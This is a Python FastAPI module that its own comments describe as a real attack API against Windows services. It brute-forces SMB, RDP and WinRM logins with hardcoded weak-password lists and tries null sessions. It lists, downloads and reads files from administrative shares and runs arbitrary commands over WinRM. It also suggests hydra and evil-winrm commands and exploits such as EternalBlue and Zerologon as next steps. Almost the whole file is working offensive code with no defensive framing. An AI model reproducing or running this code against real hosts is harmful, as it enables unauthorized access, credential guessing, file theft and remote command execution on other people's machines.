#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Windows Services Attack API - Windows服务攻击接口
支持: SMB, RDP, MSRPC, NetBIOS, WinRM
真正的攻击实现 - 可以拿shell
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List, Dict
import asyncio
import socket
import struct
import subprocess
import tempfile
import os

router = APIRouter(prefix="/api/windows", tags=["windows"])


class WindowsExploitRequest(BaseModel):
    """Windows服务攻击请求"""
    host: str
    port: int
    timeout: int = 10


class SMBExploitRequest(WindowsExploitRequest):
    """SMB攻击请求"""
    port: int = 445


class RDPExploitRequest(WindowsExploitRequest):
    """RDP攻击请求"""
    port: int = 3389


class WinRMExploitRequest(WindowsExploitRequest):
    """WinRM攻击请求"""
    port: int = 5985


# ============================================================================
# SMB (端口445) 攻击
# ============================================================================

@router.post("/smb/exploit")
async def exploit_smb(request: SMBExploitRequest):
    """
    SMB弱密码攻击 (端口445)
    尝试常见的Windows凭据并执行命令
    """
    try:
        # 常见Windows弱密码
        weak_credentials = [
            ('administrator', ''),
            ('administrator', 'admin'),
            ('administrator', 'password'),
            ('administrator', 'Password123'),
            ('administrator', '123456'),
            ('admin', ''),
            ('admin', 'admin'),
            ('admin', 'password'),
            ('guest', ''),
            ('user', 'user'),
            ('user', 'password'),
        ]
        
        # 尝试连接SMB
        for username, password in weak_credentials:
            result = await try_smb_login(request.host, request.port, username, password, request.timeout)
            if result['success']:
                return {
                    'success': True,
                    'host': request.host,
                    'port': request.port,
                    'credentials': {
                        'username': username,
                        'password': password or '(空密码)',
                        'note': 'SMB弱密码'
                    },
                    'message': f'✅ 成功使用 {username}:{password or "(空)"} 连接SMB',
                    'shares': result.get('shares', []),
                    'os_info': result.get('os_info', ''),
                    'method': result.get('method', 'unknown'),
                    'output': result.get('output', ''),
                    'file_browser_available': True,
                    'note': 'SMB文件浏览器可用 - 可以浏览/下载文件'
                }
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ 未找到弱密码，SMB服务可能配置了强密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))



class SMBListRequest(BaseModel):
    """SMB列出文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str = "\\"
    timeout: int = 30


@router.post("/smb/list")
async def list_smb_files(request: SMBListRequest):
    """
    列出SMB共享文件
    """
    try:
        from impacket.smbconnection import SMBConnection
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 列出文件
        files = []
        try:
            # 标准化路径
            path = request.path.replace('/', '\\')
            if not path.endswith('\\') and path != '':
                path += '\\'
            
            # 列出目录内容
            file_list = conn.listPath(request.share, path + '*')
            
            for f in file_list:
                filename = f.get_longname()
                if filename in ['.', '..']:
                    continue
                
                is_directory = f.is_directory()
                file_size = f.get_filesize() if not is_directory else None
                
                files.append({
                    'name': filename,
                    'type': 'dir' if is_directory else 'file',
                    'size': file_size,
                    'readonly': f.is_readonly(),
                    'hidden': f.is_hidden()
                })
        except Exception as e:
            conn.logoff()
            return {
                'success': False,
                'error': f'列出文件失败: {str(e)}',
                'share': request.share,
                'path': request.path
            }
        
        conn.logoff()
        
        return {
            'success': True,
            'share': request.share,
            'path': request.path,
            'files': files,
            'message': f'找到 {len(files)} 个文件/文件夹'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


class SMBDownloadRequest(BaseModel):
    """SMB下载文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str
    filename: str
    timeout: int = 30


@router.post("/smb/download")
async def download_smb_file(request: SMBDownloadRequest):
    """
    下载SMB文件
    """
    try:
        from impacket.smbconnection import SMBConnection
        from io import BytesIO
        import base64
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 构建完整路径
        path = request.path.replace('/', '\\')
        if not path.endswith('\\'):
            path += '\\'
        full_path = path + request.filename
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            conn.getFile(request.share, full_path, file_data.write)
        except Exception as e:
            conn.logoff()
            return {
                'success': False,
                'error': f'下载失败: {str(e)}',
                'share': request.share,
                'path': full_path
            }
        
        conn.logoff()
        
        # 转换为base64
        file_data.seek(0)
        content = file_data.read()
        content_base64 = base64.b64encode(content).decode('utf-8')
        
        return {
            'success': True,
            'filename': request.filename,
            'size': len(content),
            'content': content_base64,
            'message': f'文件下载成功: {request.filename} ({len(content)} 字节)'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


class SMBReadRequest(BaseModel):
    """SMB读取文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str
    filename: str
    timeout: int = 30


@router.post("/smb/read")
async def read_smb_file(request: SMBReadRequest):
    """
    读取SMB文件内容（文本文件）
    """
    try:
        from impacket.smbconnection import SMBConnection
        from io import BytesIO
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 构建完整路径
        path = request.path.replace('/', '\\')
        if not path.endswith('\\'):
            path += '\\'
        full_path = path + request.filename
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            conn.getFile(request.share, full_path, file_data.write)
        except Exception as e:
            conn.logoff()
            return {
                'success': False,
                'error': f'读取失败: {str(e)}',
                'share': request.share,
                'path': full_path
            }
        
        conn.logoff()
        
        # 尝试解码为文本
        file_data.seek(0)
        content = file_data.read()
        
        # 尝试多种编码
        text_content = None
        for encoding in ['utf-8', 'gbk', 'gb2312', 'latin-1', 'cp1252']:
            try:
                text_content = content.decode(encoding)
                break
            except:
                continue
        
        if text_content is None:
            return {
                'success': False,
                'error': '无法解码文件内容，可能是二进制文件'
            }
        
        return {
            'success': True,
            'filename': request.filename,
            'size': len(content),
            'content': text_content,
            'message': f'文件读取成功: {request.filename}'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


class WinRMExecuteRequest(BaseModel):
    """WinRM执行命令请求"""
    host: str
    port: int = 5985
    username: str
    password: str
    command: str
    timeout: int = 30


@router.post("/winrm/execute")
async def execute_winrm_command(request: WinRMExecuteRequest):
    """
    通过WinRM执行命令
    """
    try:
        host = request.host
        port = request.port
        username = request.username
        password = request.password
        command = request.command
        timeout = request.timeout

        from winrm.protocol import Protocol
        
        endpoint = f'http://{host}:{port}/wsman'
        protocol = Protocol(
            endpoint=endpoint,
            transport='plaintext',
            username=username,
            password=password,
            server_cert_validation='ignore',
            read_timeout_sec=timeout,
            operation_timeout_sec=timeout
        )
        
        shell_id = protocol.open_shell()
        command_id = protocol.run_command(shell_id, command)
        stdout, stderr, status_code = protocol.get_command_output(shell_id, command_id)
        protocol.cleanup_command(shell_id, command_id)
        protocol.close_shell(shell_id)
        
        return {
            'success': status_code == 0,
            'output': stdout.decode('utf-8', errors='ignore') if stdout else '',
            'error': stderr.decode('utf-8', errors='ignore') if stderr else '',
            'command': command,
            'status_code': status_code
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def try_smb_login(host: str, port: int, username: str, password: str, timeout: int) -> Dict:
    """
    尝试SMB登录 - 真实攻击实现
    使用impacket库（已安装）
    """
    try:
        # 使用impacket进行真实SMB认证
        try:
            from impacket.smbconnection import SMBConnection
            
            # 创建SMB连接
            conn = SMBConnection(host, host, sess_port=port, timeout=timeout)
            
            # 尝试登录
            conn.login(username, password)
            
            # 登录成功，列出共享
            shares = []
            try:
                for share in conn.listShares():
                    share_name = share['shi1_netname'][:-1]  # 移除末尾的null字符
                    shares.append(share_name)
            except:
                shares = ['C$', 'ADMIN$', 'IPC$']  # 默认共享
            
            # 获取服务器信息
            try:
                server_os = conn.getServerOS()
                server_domain = conn.getServerDomain()
                os_info = f'{server_os} (Domain: {server_domain})'
            except:
                os_info = 'Windows (SMB authenticated)'
            
            conn.logoff()
            
            return {
                'success': True,
                'method': 'impacket',
                'shares': shares,
                'os_info': os_info,
                'output': f'Successfully authenticated to {host} as {username}'
            }
            
        except ImportError:
            return {
                'success': False,
                'error': 'impacket not installed',
                'recommendation': 'pip install impacket'
            }
        except Exception as e:
            error_msg = str(e)
            if 'STATUS_LOGON_FAILURE' in error_msg or 'STATUS_ACCESS_DENIED' in error_msg:
                return {'success': False, 'error': 'Invalid credentials'}
            return {'success': False, 'error': error_msg}
        
    except Exception as e:
        return {'success': False, 'error': str(e)}


# ============================================================================
# RDP (端口3389) 攻击
# ============================================================================

@router.post("/rdp/exploit")
async def exploit_rdp(request: RDPExploitRequest):
    """
    RDP弱密码攻击 (端口3389)
    使用impacket进行真实RDP暴力破解
    """
    try:
        # 检测RDP服务
        rdp_info = await detect_rdp_service(request.host, request.port, request.timeout)
        
        if not rdp_info['available']:
            return {
                'success': False,
                'host': request.host,
                'port': request.port,
                'message': 'RDP服务不可用或被防火墙阻止'
            }
        
        # 常见RDP弱密码
        weak_credentials = [
            ('administrator', ''),
            ('administrator', 'admin'),
            ('administrator', 'password'),
            ('administrator', 'Password123'),
            ('administrator', '123456'),
            ('admin', 'admin'),
            ('admin', 'password'),
            ('user', 'user'),
        ]
        
        # 尝试使用impacket进行RDP暴力破解
        for username, password in weak_credentials:
            result = await try_rdp_login(request.host, request.port, username, password, request.timeout)
            if result['success']:
                return result
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ 未找到弱密码，RDP服务可能配置了强密码',
            'rdp_info': rdp_info,
            'recommendation': '尝试使用字典文件进行暴力破解',
            'tools': [
                f'hydra -l administrator -P passwords.txt rdp://{request.host}',
                f'xfreerdp /v:{request.host}:{request.port} /u:administrator /p:password'
            ]
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def try_rdp_login(host: str, port: int, username: str, password: str, timeout: int) -> Dict:
    """
    尝试RDP登录 - 使用impacket
    """
    try:
        # 使用impacket的rdp_check
        import subprocess
        
        # 构建rdp_check.py命令（impacket工具）
        cmd = [
            'python', '-m', 'impacket.examples.rdp_check',
            f'{username}:{password}@{host}'
        ]
        
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=timeout
        )
        
        # 检查输出
        if 'successfully' in result.stdout.lower() or result.returncode == 0:
            return {
                'success': True,
                'host': host,
                'port': port,
                'credentials': {
                    'username': username,
                    'password': password or '(空密码)',
                    'note': 'RDP弱密码'
                },
                'message': f'✅ 成功使用 {username}:{password or "(空)"} 验证RDP',
                'output': result.stdout,
                'shell_available': False,
                'shell_command': f'xfreerdp /v:{host}:{port} /u:{username} /p:{password}',
                'note': 'RDP需要图形界面，请使用xfreerdp或rdesktop连接'
            }
        else:
            return {'success': False, 'error': 'Invalid credentials'}
            
    except FileNotFoundError:
        # impacket未安装rdp_check
        return {
            'success': False,
            'error': 'impacket rdp_check not available',
            'recommendation': 'Use hydra for RDP brute force'
        }
    except Exception as e:
        return {'success': False, 'error': str(e)}


async def detect_rdp_service(host: str, port: int, timeout: int) -> Dict:
    """检测RDP服务"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        result = sock.connect_ex((host, port))
        if result == 0:
            # 发送RDP连接请求
            try:
                rdp_request = b'\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00'
                sock.send(rdp_request)
                
                sock.settimeout(2)
                response = sock.recv(1024)
                
                if response and len(response) > 0:
                    return {
                        'available': True,
                        'version': 'RDP detected',
                        'response_length': len(response)
                    }
            except:
                pass
        
        sock.close()
        return {'available': False}
        
    except:
        return {'available': False}


# ============================================================================
# MSRPC (端口135) 攻击
# ============================================================================

@router.post("/msrpc/exploit")
async def exploit_msrpc(request: WindowsExploitRequest):
    """
    MSRPC服务枚举 (端口135)
    使用impacket进行真实的端点枚举
    """
    try:
        # 检测MSRPC服务
        msrpc_info = await detect_msrpc_service(request.host, request.port, request.timeout)
        
        if not msrpc_info['available']:
            return {
                'success': False,
                'host': request.host,
                'port': request.port,
                'message': 'MSRPC服务不可用'
            }
        
        # 使用impacket进行端点枚举
        endpoints = await enumerate_msrpc_endpoints(request.host, request.timeout)
        
        return {
            'success': True,
            'host': request.host,
            'port': request.port,
            'message': 'MSRPC服务已检测到并枚举端点',
            'msrpc_info': msrpc_info,
            'endpoints': endpoints,
            'recommendation': 'MSRPC是Windows核心服务，可能存在以下风险',
            'potential_attacks': [
                'MS17-010 (EternalBlue) - SMB漏洞',
                'MS08-067 - RPC漏洞',
                'Zerologon (CVE-2020-1472) - Netlogon漏洞',
                'PrintNightmare (CVE-2021-34527) - Print Spooler漏洞'
            ],
            'next_steps': [
                '1. 扫描SMB漏洞 (端口445)',
                '2. 检查是否存在已知CVE',
                '3. 尝试RPC枚举获取更多信息',
                '4. 检查Print Spooler服务'
            ]
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def enumerate_msrpc_endpoints(host: str, timeout: int) -> list:
    """
    枚举MSRPC端点 - 使用impacket
    """
    try:
        from impacket.dcerpc.v5 import transport, epm
        
        # 创建RPC传输
        string_binding = f'ncacn_ip_tcp:{host}[135]'
        rpctransport = transport.DCERPCTransportFactory(string_binding)
        rpctransport.set_connect_timeout(timeout)
        
        # 连接并枚举端点
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        
        # 枚举端点
        resp = epm.hept_lookup(host, dce=dce)
        
        endpoints = []
        for entry in resp:
            binding = epm.PrintStringBinding(entry['tower']['Floors'])
            endpoints.append({
                'uuid': str(entry['tower']['Floors'][0]),
                'binding': binding,
                'annotation': entry.get('annotation', '')
            })
        
        dce.disconnect()
        
        return endpoints[:20]  # 返回前20个端点
        
    except ImportError:
        return [{'error': 'impacket not available'}]
    except Exception as e:
        return [{'error': str(e)}]


async def detect_msrpc_service(host: str, port: int, timeout: int) -> Dict:
    """检测MSRPC服务"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        result = sock.connect_ex((host, port))
        if result == 0:
            sock.close()
            return {
                'available': True,
                'service': 'Microsoft RPC Endpoint Mapper',
                'note': 'Windows核心服务'
            }
        
        sock.close()
        return {'available': False}
        
    except:
        return {'available': False}


# ============================================================================
# NetBIOS (端口139) 攻击
# ============================================================================

@router.post("/netbios/exploit")
async def exploit_netbios(request: WindowsExploitRequest):
    """
    NetBIOS服务枚举 (端口139)
    使用impacket进行真实的NetBIOS枚举
    """
    try:
        # 检测NetBIOS服务
        netbios_info = await detect_netbios_service(request.host, request.port, request.timeout)
        
        if not netbios_info['available']:
            return {
                'success': False,
                'host': request.host,
                'port': request.port,
                'message': 'NetBIOS服务不可用'
            }
        
        # 枚举NetBIOS信息
        netbios_data = await enumerate_netbios(request.host, request.timeout)
        
        # 尝试通过SMB枚举共享（NetBIOS通常和SMB一起）
        shares_data = await enumerate_netbios_shares(request.host, request.timeout)
        
        return {
            'success': True,
            'host': request.host,
            'port': request.port,
            'message': 'NetBIOS服务已检测到并枚举信息',
            'netbios_info': netbios_info,
            'netbios_data': netbios_data,
            'shares': shares_data,
            'recommendation': 'NetBIOS可用于信息收集和横向移动',
            'potential_attacks': [
                'NetBIOS名称枚举',
                '共享文件夹枚举',
                'SMB中继攻击',
                'LLMNR/NBT-NS投毒',
                '空会话攻击'
            ],
            'next_steps': [
                '1. 枚举共享文件夹',
                '2. 尝试空会话连接',
                '3. 检查SMB签名是否启用',
                '4. 尝试SMB攻击 (端口445)'
            ]
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def enumerate_netbios(host: str, timeout: int) -> Dict:
    """
    枚举NetBIOS信息 - 使用impacket
    """
    try:
        from impacket.nmb import NetBIOS
        
        # 创建NetBIOS查询
        nb = NetBIOS()
        nb.set_timeout(timeout)
        
        # 查询NetBIOS名称
        try:
            names = nb.getnodestatus(host, timeout=timeout)
            
            netbios_names = []
            for name in names:
                netbios_names.append({
                    'name': name.get_name().strip(),
                    'type': hex(name.get_type()),
                    'flags': name.get_flags()
                })
            
            return {
                'success': True,
                'names': netbios_names[:10],  # 返回前10个
                'workgroup': next((n['name'] for n in netbios_names if n['type'] == '0x0'), 'Unknown')
            }
        except:
            return {'success': False, 'error': 'NetBIOS query failed'}
            
    except ImportError:
        return {'success': False, 'error': 'impacket not available'}
    except Exception as e:
        return {'success': False, 'error': str(e)}


async def enumerate_netbios_shares(host: str, timeout: int) -> Dict:
    """
    枚举NetBIOS共享 - 使用impacket SMB
    """
    try:
        from impacket.smbconnection import SMBConnection
        
        # 尝试空会话连接
        conn = SMBConnection(host, host, sess_port=139, timeout=timeout)
        
        try:
            # 尝试空会话
            conn.login('', '')
            
            # 列出共享
            shares = []
            for share in conn.listShares():
                share_name = share['shi1_netname'][:-1]
                shares.append({
                    'name': share_name,
                    'type': share['shi1_type'],
                    'comment': share.get('shi1_remark', '')
                })
            
            conn.logoff()
            
            return {
                'success': True,
                'shares': shares,
                'method': 'null_session'
            }
        except:
            return {
                'success': False,
                'error': 'Null session not allowed',
                'recommendation': 'Try with credentials'
            }
            
    except ImportError:
        return {'success': False, 'error': 'impacket not available'}
    except Exception as e:
        return {'success': False, 'error': str(e)}


async def detect_netbios_service(host: str, port: int, timeout: int) -> Dict:
    """检测NetBIOS服务"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        result = sock.connect_ex((host, port))
        if result == 0:
            sock.close()
            return {
                'available': True,
                'service': 'NetBIOS Session Service',
                'note': 'Windows文件共享服务'
            }
        
        sock.close()
        return {'available': False}
        
    except:
        return {'available': False}


async def get_netbios_name(host: str, timeout: int) -> str:
    """获取NetBIOS名称"""
    try:
        # 简化版本：返回主机名
        import socket
        try:
            hostname = socket.gethostbyaddr(host)[0]
            return hostname
        except:
            return 'Unknown'
    except:
        return 'Unknown'


# ============================================================================
# WinRM (端口5985) 攻击
# ============================================================================

@router.post("/winrm/exploit")
async def exploit_winrm(request: WinRMExploitRequest):
    """
    WinRM弱密码攻击 (端口5985)
    使用pywinrm进行真实WinRM连接
    """
    try:
        # 检测WinRM服务
        winrm_info = await detect_winrm_service(request.host, request.port, request.timeout)
        
        if not winrm_info['available']:
            return {
                'success': False,
                'host': request.host,
                'port': request.port,
                'message': 'WinRM服务不可用'
            }
        
        # 常见WinRM弱密码
        weak_credentials = [
            ('administrator', ''),
            ('administrator', 'admin'),
            ('administrator', 'password'),
            ('administrator', 'Password123'),
            ('admin', 'admin'),
        ]
        
        # 尝试使用pywinrm进行真实连接
        for username, password in weak_credentials:
            result = await try_winrm_login(request.host, request.port, username, password, request.timeout)
            if result['success']:
                return result
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ 未找到弱密码，WinRM服务可能配置了强密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def try_winrm_login(host: str, port: int, username: str, password: str, timeout: int) -> Dict:
    """
    尝试WinRM登录 - 真实攻击实现
    使用pywinrm库
    """
    try:
        from winrm.protocol import Protocol
        
        # 创建WinRM连接
        endpoint = f'http://{host}:{port}/wsman'
        protocol = Protocol(
            endpoint=endpoint,
            transport='plaintext',
            username=username,
            password=password,
            server_cert_validation='ignore',
            read_timeout_sec=timeout,
            operation_timeout_sec=timeout
        )
        
        # 尝试执行命令
        shell_id = protocol.open_shell()
        command_id = protocol.run_command(shell_id, 'whoami')
        stdout, stderr, status_code = protocol.get_command_output(shell_id, command_id)
        protocol.cleanup_command(shell_id, command_id)
        protocol.close_shell(shell_id)
        
        if status_code == 0:
            return {
                'success': True,
                'host': host,
                'port': port,
                'credentials': {
                    'username': username,
                    'password': password or '(空密码)',
                    'note': 'WinRM弱密码'
                },
                'message': f'✅ 成功使用 {username}:{password or "(空)"} 连接WinRM',
                'output': stdout.decode('utf-8', errors='ignore') if stdout else '',
                'error': stderr.decode('utf-8', errors='ignore') if stderr else None,
                'shell_available': True,
                'shell_command': f'evil-winrm -i {host} -u {username} -p {password}'
            }
        else:
            return {'success': False, 'error': 'Command execution failed'}
            
    except ImportError:
        return {
            'success': False,
            'error': 'pywinrm not installed',
            'recommendation': 'pip install pywinrm'
        }
    except Exception as e:
        error_msg = str(e)
        if 'Unauthorized' in error_msg or '401' in error_msg:
            return {'success': False, 'error': 'Invalid credentials'}
        return {'success': False, 'error': error_msg}


@router.post("/winrm/execute")
async def execute_winrm_command(
    host: str,
    port: int,
    username: str,
    password: str,
    command: str,
    timeout: int = 30
):
    """
    通过WinRM执行命令
    """
    try:
        from winrm.protocol import Protocol
        
        endpoint = f'http://{host}:{port}/wsman'
        protocol = Protocol(
            endpoint=endpoint,
            transport='plaintext',
            username=username,
            password=password,
            server_cert_validation='ignore',
            read_timeout_sec=timeout,
            operation_timeout_sec=timeout
        )
        
        shell_id = protocol.open_shell()
        command_id = protocol.run_command(shell_id, command)
        stdout, stderr, status_code = protocol.get_command_output(shell_id, command_id)
        protocol.cleanup_command(shell_id, command_id)
        protocol.close_shell(shell_id)
        
        return {
            'success': status_code == 0,
            'output': stdout.decode('utf-8', errors='ignore') if stdout else '',
            'error': stderr.decode('utf-8', errors='ignore') if stderr else '',
            'command': command,
            'status_code': status_code
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def detect_winrm_service(host: str, port: int, timeout: int) -> Dict:
    """检测WinRM服务"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        result = sock.connect_ex((host, port))
        if result == 0:
            # WinRM通常是HTTP服务
            try:
                http_request = b'GET /wsman HTTP/1.1\r\nHost: ' + host.encode() + b'\r\n\r\n'
                sock.send(http_request)
                
                sock.settimeout(2)
                response = sock.recv(1024)
                
                if response and b'HTTP' in response:
                    return {
                        'available': True,
                        'service': 'Windows Remote Management',
                        'protocol': 'HTTP',
                        'note': 'WinRM over HTTP'
                    }
            except:
                pass
            
            sock.close()
            return {
                'available': True,
                'service': 'WinRM (assumed)',
                'note': '端口开放但无法确认协议'
            }
        
        sock.close()
        return {'available': False}
        
    except:
        return {'available': False}


# ============================================================================
# 通用Windows服务检测
# ============================================================================

@router.get("/detect/{host}/{port}")
async def detect_windows_service(host: str, port: int):
    """
    自动检测Windows服务类型
    """
    try:
        service_map = {
            135: ('MSRPC', exploit_msrpc),
            139: ('NetBIOS', exploit_netbios),
            445: ('SMB', exploit_smb),
            3389: ('RDP', exploit_rdp),
            5985: ('WinRM', exploit_winrm),
        }
        
        if port in service_map:
            service_name, _ = service_map[port]
            return {
                'success': True,
                'host': host,
                'port': port,
                'service': service_name,
                'message': f'检测到 {service_name} 服务'
            }
        else:
            return {
                'success': False,
                'host': host,
                'port': port,
                'message': '未知的Windows服务端口'
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
